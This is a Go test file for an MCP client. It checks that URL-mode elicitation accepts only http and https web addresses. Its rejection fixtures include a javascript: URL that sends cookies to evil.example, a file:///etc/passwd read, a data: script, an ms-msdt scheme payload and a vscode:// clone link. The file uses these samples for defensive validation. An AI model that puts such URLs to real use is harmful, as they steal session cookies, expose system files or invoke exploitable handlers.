package client

import (
	"encoding/json"
	"strings"
	"testing"

	"github.com/pbednarcik/flexmcp/mcp"
)

// urlModeDeclared declares URL-mode elicitation, so that the mode check
// passes and only the URL decides.
var urlModeDeclared = WithClientCapabilities(mcp.ClientCapabilities{Elicitation: &mcp.ElicitationCapability{URL: &struct{}{}}})

// unopenableURLs are values of a URL-mode elicitation's url that are no web
// address a user can be shown and sent to (ClientFeatures.md row 7: the
// request carries a valid url; rows 13-14: the client shows its host and
// opens it in a browser).
var unopenableURLs = map[string]string{
	"javascript":                  "javascript:fetch('https://evil.example/?c='+document.cookie)",
	"file":                        "file:///etc/passwd",
	"data":                        "data:text/html,<script>alert(1)</script>",
	"a custom scheme":             "ms-msdt:/id PCWDiagnostic /skip force",
	"a custom scheme with a host": "vscode://vscode.git/clone?url=https://evil.example/r",
	"relative":                    "/consent",
	"not a url":                   "click here to sign in",
	"https without a host":        "https:///consent",
	"https, opaque":               "https:auth.example.com/consent",
	"a port without a host":       "https://:443/consent",
}

// openableURLs are http and https URLs with a host, in any letter case.
var openableURLs = map[string]string{
	"https":            "https://auth.example.com/consent?x=1",
	"http":             "http://localhost:8080/consent",
	"upper-case https": "HTTPS://Auth.Example.com/consent",
}

// A URL-mode elicitation reaches the handler only when its url is an http or
// https URL with a host, on the multi round-trip path; any other fails the
// call before the handler sees it.
func TestAURLElicitationReachesTheHandlerOnlyAsAWebAddress(t *testing.T) {
	for name, raw := range unopenableURLs {
		t.Run(name, func(t *testing.T) {
			// Given a server that asks for a URL-mode elicitation of raw.
			handler := &countingElicitationHandler{}
			tr := &scriptedTransport{respond: elicitationScript(mcp.ElicitationParams{Mode: mcp.ElicitationModeURL, Message: "sign in", URL: raw})}
			c := connectScripted(t, tr, WithElicitationHandler(handler), urlModeDeclared)

			// When a tool call meets it.
			_, err := c.CallTool(t.Context(), mcp.CallToolRequest{Params: mcp.CallToolParams{Name: "ask"}})

			// Then the call fails and the handler never saw the URL.
			if err == nil || !strings.Contains(err.Error(), "invalid elicitation params") || handler.calls.Load() != 0 {
				t.Fatalf("url %q: handler called %d times, call error %v; want the elicitation refused as invalid before the handler",
					raw, handler.calls.Load(), err)
			}
		})
	}
	for name, raw := range openableURLs {
		t.Run(name, func(t *testing.T) {
			handler := &countingElicitationHandler{}
			tr := &scriptedTransport{respond: elicitationScript(mcp.ElicitationParams{Mode: mcp.ElicitationModeURL, Message: "sign in", URL: raw})}
			c := connectScripted(t, tr, WithElicitationHandler(handler), urlModeDeclared)

			_, _ = c.CallTool(t.Context(), mcp.CallToolRequest{Params: mcp.CallToolParams{Name: "ask"}})

			if handler.calls.Load() == 0 {
				t.Fatalf("url %q never reached the handler", raw)
			}
		})
	}
}

// On the handshake-era path a server's elicitation/create whose url is no
// web address is answered on the wire with invalid params, as one without a
// url is, and never reaches the handler; a web address does.
func TestAHandshakeEraURLElicitationIsAnsweredInvalidUnlessAWebAddress(t *testing.T) {
	handler := &countingElicitationHandler{}
	p := newPipePeer(t, WithElicitationHandler(handler), urlModeDeclared)
	request := func(id int, raw string) {
		t.Helper()
		line, err := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": id, "method": "elicitation/create",
			"params": map[string]any{"mode": "url", "message": "sign in", "url": raw}})
		if err != nil {
			t.Fatal(err)
		}
		if _, err := p.write.Write(append(line, '\n')); err != nil {
			t.Fatal(err)
		}
	}

	id := 0
	for name, raw := range unopenableURLs {
		t.Run(name, func(t *testing.T) {
			id++
			before := handler.calls.Load()
			request(id, raw)
			response := p.next()
			details, _ := response["error"].(map[string]any)
			code, _ := details["code"].(float64)
			message, _ := details["message"].(string)
			if int(code) != mcp.INVALID_PARAMS || !strings.HasPrefix(message, "invalid elicitation params") || handler.calls.Load() != before {
				t.Fatalf("url %q: answered %v, handler called %d times; want error %d \"invalid elicitation params...\" before the handler",
					raw, response, handler.calls.Load()-before, mcp.INVALID_PARAMS)
			}
		})
	}
	for name, raw := range openableURLs {
		t.Run(name, func(t *testing.T) {
			id++
			before := handler.calls.Load()
			request(id, raw)
			response := p.next()
			if response["error"] != nil || handler.calls.Load() != before+1 {
				t.Fatalf("url %q: answered %v, handler called %d times; want a result from the handler",
					raw, response, handler.calls.Load()-before)
			}
		})
	}
}
